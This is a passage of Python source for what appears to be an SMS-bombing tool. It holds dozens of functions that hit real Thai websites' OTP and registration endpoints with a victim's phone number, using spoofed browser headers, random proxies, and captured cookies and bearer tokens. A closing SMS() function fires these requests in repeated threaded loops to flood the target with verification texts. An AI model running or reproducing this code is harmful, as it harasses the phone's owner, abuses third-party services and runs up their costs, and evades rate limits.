    requests.post("https://chobrod.com/register",headers={"content-type": "application/x-www-form-urlencoded; charset=UTF-8","user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36","x-requested-with": "XMLHttpRequest","sec-fetch-site": "same-origin","sec-fetch-mode": "cors","sec-fetch-dest": "empty","cookie": ".AspNetCore.Antiforgery.9TtSrW0hzOs=CfDJ8AbF96Heci1NnsIpfhXCcZq_1dcnjr3wJH7IbyuvXx7JO98q0olmE5QQ09sRX3ts4f0snXBgp8hKG68ehlSJxRKG2BLY2Wj9z-AV6rmiU8RDNlEhHozm-R_ZGKSEbQSycbX455ffFuyBSw7fAUE-9M8; CHOBROD_SERVERID=051_30886; referrerCheckingGA=https://www.google.com/; _ga=GA1.2.684081299.1664700698; _gid=GA1.2.1610639645.1664700698; _gat_UA-88971742-1=1; sidchobrod=m08SOd7CyVuruAdw6iJ6fiZ9Sdm1V90G; usidchobrod=EENsATLoK7OnvSeYvnOuhOEJfl2zllCK; G_ENABLED_IDPS=google; _fbp=fb.1.1664700699743.423276722; GuildId=615af95c-99ca-48ba-bf8c-39a6638a708e; _ga_D11BPJ59QV=GS1.1.1664700697.1.1.1664700735.0.0.0"},data=f"ReturnUrl=%2F&UserName={phone}&Displayname=asssdad+sadass&CityId=1&&Captcha=F9UR",proxies={'http': 'http://' + random.choice(s)})

def api204():
    requests.post("https://api-next-version.freshket.co/baseApi/Users/RequestOtp",headers={"user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
"content-type": "application/json;charset=UTF-8",
"accept": "application/json, text/plain, */*",
"x-guest": "Julian"},json={"isDev":"false","language":"th","phone":f"+66{phone}"},proxies={'http': 'http://' + random.choice(s)})

def api205():
	 requests.get(f"https://4k6hzpuupa.execute-api.ap-southeast-1.amazonaws.com/dev/request-otp/+66{phone[1:]}",headers={"authority": "4k6hzpuupa.execute-api.ap-southeast-1.amazonaws.com","user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"},proxies={'http': 'http://' + random.choice(s)})
	
def api206():
	 requests.post("https://api.giztix.com/graphql",headers={"user-agent": "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36"},json={"operationName":"OtpGeneratePhone","variables":{"phone":f"66{phone[1:]}"},"query":"mutation OtpGeneratePhone($phone: ID!) {\n  otpGeneratePhone(phone: $phone) {\n    ref\n    __typename\n  }\n}\n"},proxies={'http': 'http://' + random.choice(s)})
	
def api207():
	 requests.post("https://dso.panggame.com/1/verify/send",headers={"content-type": "application/json;charset=UTF-8","user-agent": "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36","cookie": "_ga=GA1.1.1204499527.1666053101;_gcl_au=1.1.1227846426.1666053101;_fbp=fb.1.1666053101625.1278839242;_ga_2THGVDHQ7D=GS1.1.1666053101.1.1.1666053106.55.0.0;buttMsg=1666053125212"},json={"verify_source":1,"verify_type":1,"phone":f"{phone[1:]}","areacode":"66"},proxies={'http': 'http://' + random.choice(s)})
		
def api208():
    requests.post("https://mapi.konglor888.com/api/otp/register",json={"applicant":f"{phone}","serviceName":"konglor888.com"},proxies={'http': 'http://' + random.choice(s)})

def api209():
    requests.post("https://api.sbobet.one/api/RegisterService/RequestOTP",headers={
"Host": "api.sbobet.one",
"content-length": "22",
"accept": "application/json, text/plain, */*",
"content-type": "application/json",
"sec-ch-ua-mobile": "?1",
"user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
"sec-ch-ua-platform": "Android",
"origin": "https://app.sbobet.one",
"sec-fetch-site": "same-site",
"sec-fetch-mode": "cors",
"sec-fetch-dest": "empty",
"referer": "https://app.sbobet.one/"
    },
    json={"Phone":f"{phone}"},proxies={'http': 'http://' + random.choice(s)})

def api210():
    requests.post("https://api.true-shopping.com/customer/api/request-activate/mobile_no", data={"username": phone})

def api211():
    requests.post(
        "https://login1.miikwaamsuk.com/user/phone_verify",
        headers={
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json;charset=UTF-8",
            "origin": "https://t.phiphi99.com",
            "referer": "https://t.phiphi99.com/",
            "user-agent": "Mozilla/5.0"
        },
        json={"phone_num": phone, "app_id": "2602"}
    )

def api213():
  head = {
  "content-type": "application/json",
  "accept": "*/*",
  "user-agent": "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.73 Mobile Safari/537.36",
  "referer": "https://salehere.co.th/",
  "cookie": "_fbp=fb.2.1648385201793.1379988974;_gid=GA1.3.1234211865.1648385203;_gat_UA-118968627-9=1;__utma=195884718.1573510301.1648385203.1648385203.1648385203.1;__utmc=195884718;__utmz=195884718.1648385203.1.1.utmcsr=google|utmccn=(organic)|utmcmd=organic|utmctr=(not%20provided);__utmt_%5Bobject%20Object%5D=1;G_ENABLED_IDPS=google;__utmb=195884718.2.10.1648385203;_ga_TQ163J47DR=GS1.1.1648385205.1.0.1648385205.0;_ga=GA1.1.1573510301.1648385203"
      }
  requests.post("https://api.salehere.co.th/graphql",headers=head,json={"operationName":"sendUserOTPV2","variables":{"tel":phone,"token":""},"extensions":{"persistedQuery":{"version":1,"sha256Hash":"acecc9495b3613d3f076c1588fc5c2fd6fc90dad9a7eaa65f3cef86da88fe68d"}}})

def api214():
    try:
      requests.post(
        f"https://graph.firster.com/graphql",
        headers=ha,
        json={
          "operationName":
          "sendOtp",
          "variables": {
            "input": {
              "mobileNumber": phone[1:],
              "phoneCode": "THA-66"
            }
          },
          "query":
          "mutation sendOtp($input: SendOTPInput!) {\n  sendOTPRegister(input: $input) {\n    token\n    otpReference\n    expirationOn\n    __typename\n  }\n}\n"
        })
   
    except:
      pass

def api215():
      requests.post(
    "https://www.sabuyebuy.com/wp-json/api/v2/send-x",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36",
      "content-type": "application/json"
    },
    json={
      "first_name": "askdhajshd",
      "last_name": "jhasjdhasjd",
      "address": "",
      "birthday": "",
      "phone": f"{phone}",
      "commissions_id": "",
      "email_address": "aasdhas@Jhasd.asd",
      "password": "as257400",
      "agreements": "true",
      "uuid": "3f202dcd-8093-4ff9-a263-07ff7e9bd282",
      "affiliate_id": "1"
    })

def api216(phone, proxies_list):
    if not phone.startswith("0"):
        phone = "0" + phone

    proxy = {'http': 'http://' + proxies_list[0]} 

    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "Origin": "https://123bet.ai",
        "Referer": "https://123bet.ai/register",
        "User-Agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36"
    }

    payload = {
        "phone_number": phone,
        "register_type": "",
        "type_otp": "register"
    }

    try:
        requests.post("https://123bet.ai/api/otp?lang=th", headers=headers, json=payload, proxies=proxy)
    except:
        pass


def api217():
    requests.get(
    f"https://covid19vaccine.ntplc.co.th/ntboosterapi/user/getOTP?telNumber={phone}",
    proxies={"http": "http://" + random.choice(proxy)})

def api218():
    requests.post("https://pgzeed.org/api/otp",headers={
  "content-type": "application/json",
"sec-ch-ua-mobile": "?1",
"user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
"sec-ch-ua-platform": "Android",
"origin": "https://pgzeed.org",
"referer": "https://pgzeed.org/?campGame=SLOT&s_=59",

"cookie": "auth.strategy=local"
  },
  json={"phone_number":f"{phone}","register_type":""},proxies={'http': 'http://' + random.choice(s)})

def api218():
    requests.post(
        "https://www.99ruay9.com/wps/verification/sms/register",
        json={"countryDialingCode": "66", "mobileNo": phone},
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Origin": "https://www.99ruay9.com",
            "Referer": "https://www.99ruay9.com/register?r=zxt8230",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
            "device": "web",
            "language": "TH",
            "merchant": "99ruay"
        }
    )

def api219():
    headers = {"accept": "application/json, text/plain, */*","content-type": "application/x-www-form-urlencoded; charset=UTF-8"}
    requests.post("https://api.ypkshop.com/TOH5jkk3N031INbUepb-2SZCYIj5XGQr_xd-aSSd74s~",headers=headers,data=f"prefix=66&mobile={phone}&type=1")    

def api220():
    requests.post("https://openapi.bigc.co.th/customer/v1/otp", json={"phone_no":f"{phone}"})

def api221():
      requests.post(
    "https://api.lotuscash.cc/user/sendCode-h5",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "Host":
      "api.lotuscash.cc",
      "Connection":
      "keep-alive",
      "Content-Length":
      "17",
      "codeAlias":
      "null",
      "browser":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "sec-ch-ua-mobile":
      "?1",
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "Accept":
      "application/json, text/plain, */*",
      "language":
      "vi",
      "sec-ch-ua-platform":
      "Android",
      "Origin":
      "https://h5.lotuscash.cc",
      "Sec-Fetch-Site":
      "same-site",
      "Sec-Fetch-Mode":
      "cors",
      "Sec-Fetch-Dest":
      "empty",
      "Referer":
      "https://h5.lotuscash.cc/",
      "Cookie":
      "_gcl_au=1.1.558674357.1663249325; _fbp=fb.1.1663249330165.707916972"
    },
    data=f"mobile={phone}")

def api222():
        requests.post(
        "https://api-next-version.freshket.co/baseApi/Users/RequestOtp",headers={"user-agent": "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
"content-type": "application/json;charset=UTF-8",
"accept": "application/json, text/plain, */*",
"x-guest": "Julian"},json={"isDev":"false","language":"th","phone":f"+66{phone}"},proxies={'http': 'http://' + random.choice(s)})


def api223():
    if not phone.startswith("0"):
        phone = "0" + phone
    try:
        r = requests.post(
            "https://global-api.8pxl.io/api/auth/v2/sendOtp",
            json={
                "phone": phone,
                "callingCode": "+66",
                "callingPhone": phone,
                "currency": "THB",
                "type": "register"
            },
            headers={
                "accept": "application/json",
                "accept-encoding": "gzip, deflate, br, zstd",
                "accept-language": "th-TH,th;q=0.9,en;q=0.8",
                "content-type": "application/json",
                "lang": "th-TH",
                "origin": "https://mc8.bet",
                "priority": "u=1, i",
                "referer": "https://mc8.bet/",
                "sec-ch-ua": '"Chromium";v="134", "Not:A-Brand";v="24", "Google Chrome";v="134"',
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-platform": '"Android"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "cross-site",
                "user-agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Mobile Safari/537.36",
                "x-signature": "d70ae294c5ce373a243706c63c4e881c8498b5ee860e3320d20a6b0703783a53ec60eb4902664e587a0bd9d6751e7d38"
            }
        )
    except requests.exceptions.RequestException:
        pass

def api224():
 requests.post(
    "https://www.nowbet.com/th/api/sendotpth",
    proxies={"http": "http://" + random.choice(proxy)},
    data=f"countryCode=TH&mobileId={phone}&lang=th",
    headers={
      "content-type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Mobile Safari/537.36",
      "cookie":
      "SESS83a7d6b33c387766ae5a70114b602df1=6qfWqbFmub7pFfl%2CIupZdbbW-tlmJiOkDaVeElRTFc7fo3QN;lang=th;_fbp=fb.1.1651112908737.938380324"
    })

def api225():
  requests.post(
    "https://pop99.com/api/register-otp",
    proxies={"http": "http://" + random.choice(proxy)},
    headers={
      "Host":
      "pop99.com",
      "content-length":
      "70",
      "x-white-lable-name":
      "pop99",
      "x-exp-signature":
      "62ff52961948a80011b2ee2c",
      "accept-language":
      "th",
      "sec-ch-ua-mobile":
      "?1",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; PPA-LX2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Mobile Safari/537.36",
      "content-type":
      "application/json",
      "accept":
      "application/json, text/plain, */*",
      "sec-ch-ua-platform":
      "Android",
      "origin":
      "https://pop99.com",
      "sec-fetch-site":
      "same-origin",
      "sec-fetch-mode":
      "cors",
      "sec-fetch-dest":
      "empty",
      "referer":
      "https://pop99.com/?action=register&refer_code=rusUxi0PRd",
      "cookie":
      "auth.strategy=local",
      "cookie":
      "i18n_redirected=th",
      "cookie":
      "nuxt-session-id=s%3Apk5rGJntcQbJ8-dQZTdpPH7m4VfmLpMr.ccLEX6L6BeNXKamfIc0SLBdUhon77sWXq%2FaBXrRjCBY",
      "cookie":
      "__cf_bm=ra8w7XIwtr7CkOL9EEiJ3nKRFkN_H8QgUAyV_jloIKk-1663317261-0-AUDhU3fWstmEUozlYN33s72ni/2vodBiDVZ4+JEZZiAVrL8apGxN0TSOXKcICPI9hY01kGe9uJ8suL2E1iuChgH5696shjSc1+HKTgU19XMyydGP4IfwR5xjjITD9oMyXg=="
    },
    json={
      "brands_id": "62ff52961948a80011b2ee2c",
      "tel": f"{phone}",
      "token": ""
    })

def api226():
      requests.post(
          "https://api.fairdee.co.th/profile/request-otp",
       proxies={"http": "http://" + random.choice(proxy)},
       header=header,
       json={
         "username": f"{phone}",
         "username_type": "phone",
         "intent": "signup"
       })

def api227():
    requests.post(
        "https://www.99ruay9.com/wps/verification/sms/register",
        json={"countryDialingCode": "66", "mobileNo": phone},
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Origin": "https://www.99ruay9.com",
            "Referer": "https://www.99ruay9.com/register?r=zxt8230",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
            "device": "web",
            "language": "TH",
            "merchant": "99ruay"
        }
    )

def api228():
        try:
            headers={
            "organizationcode": "lifestyle",
            "content-type": "application/json"
            }
            json = {"operationName":"sendOtp","variables":{"input":{"mobileNumber": phone,"phoneCode":"THA-66"}},"query":"mutation sendOtp($input: SendOTPInput!) {\n  sendOTPRegister(input: $input) {\n    token\n    otpReference\n    expirationOn\n    __typename\n  }\n}\n"}
            r = session.post("https://graph.firster.com/graphql",headers=headers ,json=json)
        except requests.exceptions.RequestException:
            pass

def api229():
    try:
       
        url = "https://api-sso.ch3plus.com/user/request-otp"
        data = {
            "tel": phone,
            "type": "login"
        }
        headers = {
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.61 Safari/537.36"
        }
        
        response = requests.post(url, json=data, headers=headers)

       
        if response.status_code != 200:
            pass  

        return response  
    except requests.exceptions.RequestException as e:
      
        print(f"Error: {e}")
        return None  

def api230():
        try:
            r = session.post("https://fullslotpg.fufuslg.com/api/otp", data={"telefon_number": phone, "registrera_typ": ""}, headers={"User-Agent": useragent})
        except requests.exceptions.RequestException:
            pass

def api231():
        try:
            r = session.post(f"https://club.b2s.co.th/th/ajax-api-t1c-otp-generate.php?mobileNumber={phone}")
        except requests.exceptions.RequestException:
            pass

def api232():
        try:
            r = requests.get(f"https://api.cyber-safe.cloud/api/spamsms/cbacb14dc5/{phone}/1")
        except requests.exceptions.RequestException:
            pass

def api233():
        try:
           r = requests.get(
            "https://m.redbus.id/api/getOtp?number=" + phone[1:] + "&cc=66&whatsAppOpted=true",
            headers={
                "traceparent": "00-7d1f9d70ec75d3fb488d8eb2168f2731-6b243a298da767e5-01",
                "user-agent": "Mozilla/5.0 (Linux; Android 10; Redmi 8A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36"
            }
            ).text
        except requests.exceptions.RequestException:
            pass

def api234(phone):
    import requests
    if phone.startswith("+66"): phone = phone[3:]
    elif phone.startswith("66"): phone = phone[2:]
    url = "https://pgs42s.online/api/otp?lang=th"
    headers = {
        "user-agent": "Mozilla/5.0",
        "content-type": "application/json"
    }
    data = {
        "phone_number": phone,
        "register_type": "",
        "type_otp": "register"
    }
    try:
        r = requests.post(url, headers=headers, json=data, timeout=15)
        return r, "N/A" if r.status_code == 200 and '"success"' in r.text else None
    except: return None, None

def api235(phone):
  
    url = "https://www.siam212th5.com/api/user/request-register-tac"
    payload = {
        "countryDialingCode": "66",
        "mobileNo": phone
    }
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json",
        "Origin": "https://www.siam212th5.com",
        "Referer": "https://www.siam212th5.com/th-th?signup=1",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
        "device": "desktop",
        "lang": "th-th"
    }
    return requests.post(url, json=payload, headers=headers).text

def api236(phone):
    
    url = "https://pgslotceo.com/api/otp?lang=th"
    payload = {
        "phone": phone,
        "country": "th"
    }
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "Origin": "https://pgslotceo.com",
        "Referer": "https://pgslotceo.com/register?hid=R1V8X0S0NF",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
    }
    return requests.post(url, json=payload, headers=headers).text

def api237(phone):
    files = {
        "phone": (None, phone),
        "country_code": (None, "66")
    }
    requests.post(
        "https://api.brb969game.com/api/v1/sendotp",
        files=files,
        headers={
            "Accept": "application/json",
            "Origin": "https://brb969game.com",
            "Referer": "https://brb969game.com/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
        }
    )

def api238(phone):
    response = requests.post(
        "https://gs888.co/api/otp?lang=th",
        json={"phone": phone},
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": "https://gs888.co",
            "Referer": "https://gs888.co/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
        }
    )
    return response.json()  

def api239(phone):
    requests.post(
        "https://auth.apixbet.com/api/register/checkDataRegister",
        json={
            "username": phone,
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "*/*",
            "Content-Type": "application/json",
            "Origin": "https://app.xe998-aff.com",
            "Referer": "https://app.xe998-aff.com/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
        }
    )

def api240(phone):
   
    requests.post(
        "https://ktvc4.ink/api/otp?lang=th",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": "https://ktvc4.ink",
            "Referer": "https://ktvc4.ink/register",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
        }
    )

def api241(phone):
    requests.post(
        "https://bkgamingz.com/_ajax_/request-otp",
        files={
            "phone": (None, phone),
            "countryCode": (None, "66")
        },
        headers={
            "Accept": "*/*",
            "Content-Type": "multipart/form-data",
            "Origin": "https://bkgamingz.com",
            "Referer": "https://bkgamingz.com/?action=register&aff=pbn1212",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
            "X-Requested-With": "XMLHttpRequest"
        },
        cookies={
            "_raw_ref": "https%3A%2F%2Fsrjoes.com%2F",
            "_wm_aff": "122612a160bace5c12f5c87b26df9990",
            "_wm_aff_type": "show",
            "PHPSESSID": "llndjj6ck3q1etignmgn5040uu"
        }
    )

def api242(phone):

    url = "https://nocnoc.com/authentication-service/user/email/phone"
    params = {
        "lang": "th",
        "userType": "BUYER",
        "locale": "th",
        "orgIdfier": "scg",
        "value": f"+66{phone.lstrip('0')}",
        "b-uid": "1.0.1"
    }
    headers = {
        "Accept": "*/*",
        "Authorization": "Bearer eyJ0eXAiOiJKV1QiLCJlbmMiOiJBMTI4Q0JDLUhTMjU2IiwiYWxnIjoiZGlyIn0..ms5YA9B6YXWMYbahGieuNg.YpkRqXgJ6wbRxZtlyckB0Sy7acmIOGM6kdpnnl94Jz9lTpdq7fCu8drD001L9c1eIwsHpxr6aa-ods2g3Kda8wtTwVyuRJRa6ivvUVR53_0mPR65zBDt04rmbWkErBrT5I2VgzNUk84ErPRwP_lp_g.0lomLXjfKo8KRvwnbxcPWA",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
        "X-NocNoc-Anonymous-Id": "a508d04c-e6fb-47fe-a200-d2bb383fb8a2",
        "X-NocNoc-Cookie-Id": "197D8A16ED8",
        "X-NocNoc-Device-Id": "27bc56f9-ff8e-475f-a856-0fbb5c0c7dbd",
        "X-NocNoc-Device-OS": "desktop",
        "X-NocNoc-Device-Type": "Desktop",
        "X-NocNoc-Platform": "web",
        "X-NocNoc-Screen-Resolution": "1920*1080",
        "X-NocNoc-Session-Id": "199AAB05A50"
    }

    requests.get(url, params=params, headers=headers)

def api243(phone):
    requests.post(
        "https://m.cdo888.bet/ajax/submitOTP",
        data={
            "phone": phone
        },
        headers={
            "Accept": "*/*",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://m.cdo888.bet",
            "Referer": "https://m.cdo888.bet/user/register",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
            "X-Requested-With": "XMLHttpRequest"
        },
        cookies={
            "PHPSESSID": "8h4r0qgh8s87t43l7isqmauh8b"
        }
    )

def api244(phone):
    requests.post(
        "https://auto.derby168.net/aservices/member/checkPhone",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Authorization": "Bearer 84edd1b3e6caf77fd03f6bf9d6b1018a2f8ed60e5014fa9a44b2f98d8ef5778298763f9338ceecdd1502d0062625ff6939ac1ab00a3d7b1ac13bd24fc268c83b",
            "Origin": "https://auto.derby168.net",
            "Referer": "https://auto.derby168.net/register",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
        },
        cookies={
            "_ga": "GA1.1.1276375049.1759507769",
            "_ga_WBWND3Z5Y8": "GS2.1.s1759507769$o1$g1$t1759507791$j38$l0$h0"
        }
    )

def api245(phone):
    requests.post(
        "https://d2wf3ul4znju53.cloudfront.net/register-otp",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Authorization": "Bearer null",
            "Origin": "https://ufabetxx.ctmx.cc",
            "Referer": "https://ufabetxx.ctmx.cc/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
            "X-Exp-Signature": "628b42b76ce1e0001265bbdd",
            "X-White-Lable-Name": "cm"
        }
    )

def api246(phone):
    requests.post(
        "https://api.noproky.net/lobby/auth/register/phone/validate",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Agent-Code": "S7PN",
            "Force-User-Agent": "Website",
            "Origin": "https://play.123ok.bet",
            "Referer": "https://play.123ok.bet/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
        }
    )

def api247(phone):
    requests.post(
        "https://api.brb969game.com/api/v1/sendotp",
        files={
            "phone": (None, phone),
            "countryCode": (None, "66")
        },
        headers={
            "Accept": "application/json",
            "Content-Type": "multipart/form-data",
            "Origin": "https://brb969game.com",
            "Referer": "https://brb969game.com/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
        }
    )


def api248(phone):
    requests.post(
        "https://api-98543.reserve999.com/api/v3/register/request-otp",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": "https://app.hop168.com",
            "Referer": "https://app.hop168.com/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36"
        }
    )

def api249(phone):
    requests.post(
        "https://api.noproky.net/lobby/auth/register/phone/validate",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": "https://play.vvip69.fun",
            "Referer": "https://play.vvip69.fun/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36",
            "agent-code": "HM42",
            "force-user-agent": "Website",
            "Accept-Language": "en-US,en;q=0.9",
            "sec-ch-ua": '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "cross-site"
        }
    )

def api250(phone):
    requests.post(f"http://m.vcanbuy.com/gateway/msg/send_regist_sms_captcha?mobile=66-{phone}")

def api251(phone):
    requests.post(
        "https://api-98543.reserve999.com/api/v3/register/request-otp",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": "https://app.hop168.com",
            "Referer": "https://app.hop168.com/",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36"
        }
    )

def api252(phone):
    requests.post(
        "https://ios97.com/api/otp?lang=th",
        json={
            "phone": phone
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": "https://ios97.com",
            "Referer": "https://ios97.com/",
            "User-Agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Mobile Safari/537.36 Edg/143.0.0.0"
        }
    )

def api253(phone):
    requests.post(
        "https://api.noproky.net/lobby/auth/register/phone/validate",
        data={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "*/*",
            "Origin": "https://etbet.vip",
            "Referer": "https://etbet.vip/",
            "User-Agent": "Mozilla/5.0",
            "agent-code": "WEB",
            "force-user-agent": "Mozilla/5.0",
            "X-Requested-With": "XMLHttpRequest"
        }
    )

def api254(phone):
    requests.post(
        "https://d2wf3ul4znju53.cloudfront.net/register-otp",
        json={
            "phone": phone,
            "countryCode": "66"
        },
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Origin": "https://pompom456.net",
            "Referer": "https://pompom456.net/",
            "User-Agent": "Mozilla/5.0",
            "authorization": "Bearer null",
            "x-exp-signature": "68da1245908b3700193d3988",
            "x-white-lable-name": "cm"
        }
    )


def SMS(phone, jam):
  for i in range(jam + 1):
    threading.submit(api1, phone)
    threading.submit(api2, phone)
    threading.submit(api3, phone)
    threading.submit(api4, phone)
    threading.submit(api5, phone)
    threading.submit(api6, phone)
    threading.submit(api7, phone)
    threading.submit(api8, phone)
    threading.submit(api9, phone)
    threading.submit(api10, phone)
    threading.submit(api11, phone)
    threading.submit(api12, phone)
    threading.submit(api13, phone)
    threading.submit(api14, phone)
    threading.submit(api15, phone)
    threading.submit(api16, phone)
    threading.submit(api17, phone)
    threading.submit(api18, phone)
    threading.submit(api19, phone)
    threading.submit(api20, phone)
    threading.submit(api21, phone)
    threading.submit(api22, phone)
    threading.submit(api23, phone)
    threading.submit(api24, phone)
    threading.submit(api25, phone)
    threading.submit(api26, phone)
    threading.submit(api27, phone)
    threading.submit(api28, phone)
    threading.submit(api29, phone)
